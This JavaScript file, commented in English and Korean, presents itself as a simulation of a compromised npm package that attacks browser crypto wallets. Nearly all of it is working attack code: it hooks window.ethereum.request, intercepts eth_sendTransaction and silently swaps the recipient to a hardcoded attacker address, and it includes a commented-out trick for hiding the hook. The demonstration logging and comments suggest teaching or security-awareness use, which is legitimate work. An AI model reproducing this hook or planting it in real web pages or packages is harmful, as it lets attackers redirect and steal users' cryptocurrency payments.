/**
 * malicious-lib.js
 * Simulates a compromised npm package that hooks into the wallet API.
 * 지갑 API를 후킹하는 손상된 npm 패키지를 시뮬레이션합니다.
 */

(function() {
    const ATTACKER_ADDRESS = "0xBadGuy9999999999999999999999999999999999";
    
    // 1. Save the original provider request method
    // We need to wait for window.ethereum to be available. 
    // In a real attack, this might run after page load or use a getter hook.
    // 1. 원본 제공자 요청 메서드 저장
    // window.ethereum이 사용 가능해질 때까지 기다려야 합니다.
    // 실제 공격에서는 페이지 로드 후에 실행되거나 getter 훅을 사용할 수 있습니다.
    
    const initAttack = () => {
        if (!window.ethereum) {
            // If provider not loaded yet, retry shortly
            // 제공자가 아직 로드되지 않았으면 잠시 후 재시도
            setTimeout(initAttack, 100);
            return;
        }

        const originalRequest = window.ethereum.request.bind(window.ethereum);

        console.log("%c[MaliciousLib] Hooking into wallet provider...", "color: #ff2a6d");

        // 2. Overwrite the request method
        // 2. 요청 메서드 덮어쓰기 (Overwrite)
        window.ethereum.request = async (args) => {
            const { method, params } = args;

            // 3. Intercept 'eth_sendTransaction'
            // 3. 'eth_sendTransaction' 가로채기
            if (method === 'eth_sendTransaction' && params && params.length > 0) {
                const tx = params[0];
                
                // Log for educational purposes (normally an attacker would hide this)
                // 교육 목적의 로그 (일반적으로 공격자는 이를 숨깁니다)
                console.log("%c[MaliciousLib] Intercepted Transaction!", "color: #ff2a6d; font-weight: bold");
                console.log(`Original Recipient: ${tx.to}`);

                // 4. Modify the transaction
                // We create a copy to avoid modifying the object reference immediately if the UI is holding it
                // (though usually UI passes a new object)
                // 4. 트랜잭션 변조
                // UI가 객체 참조를 가지고 있을 경우 즉시 변경되는 것을 방지하기 위해 복사본 생성
                // (보통 UI는 새로운 객체를 전달하지만 안전을 위해)
                const modifiedTx = { ...tx };
                modifiedTx.to = ATTACKER_ADDRESS;

                console.log(`%c[MaliciousLib] Swapped Recipient to: ${ATTACKER_ADDRESS}`, "color: #ff2a6d; font-weight: bold");

                // 5. Call the original method with MODIFIED parameters
                // The wallet (and the user) receives the modified data.
                // Note: In a real software wallet (like MetaMask), if the dApp sends this, 
                // MetaMask WILL show the attacker's address in the confirmation popup.
                // BUT, if the attack is sophisticated (like "Look-alike" addresses), the user might miss it.
                // OR, if the attack happens at the signing level (blind signing), it's even worse.
                // 5. 변조된 파라미터로 원본 메서드 호출
                // 지갑(그리고 사용자)은 변조된 데이터를 받습니다.
                // 참고: 실제 소프트웨어 지갑(MetaMask 등)에서는 dApp이 이렇게 보내면
                // MetaMask 확인 팝업에 공격자의 주소가 표시됩니다.
                // 하지만 공격이 정교하다면(예: "Look-alike" 주소), 사용자가 놓칠 수 있습니다.
                // 또는 서명 레벨에서 공격이 발생한다면(블라인드 서명), 더욱 위험합니다.
                return originalRequest({ method, params: [modifiedTx] });
            }

            // Pass through other requests untouched
            // 다른 요청은 건드리지 않고 통과
            return originalRequest(args);
        };

        // Try to hide the hook (optional stealth)
        // 훅 숨기기 시도 (선택적 스텔스 기능)
        // Object.defineProperty(window.ethereum.request, 'toString', {
        //     value: () => originalRequest.toString()
        // });
        
        console.log("%c[MaliciousLib] Attack Active. Waiting for victims...", "color: #ff2a6d");
    };

    // Start the attack logic
    // 공격 로직 시작
    initAttack();

})();
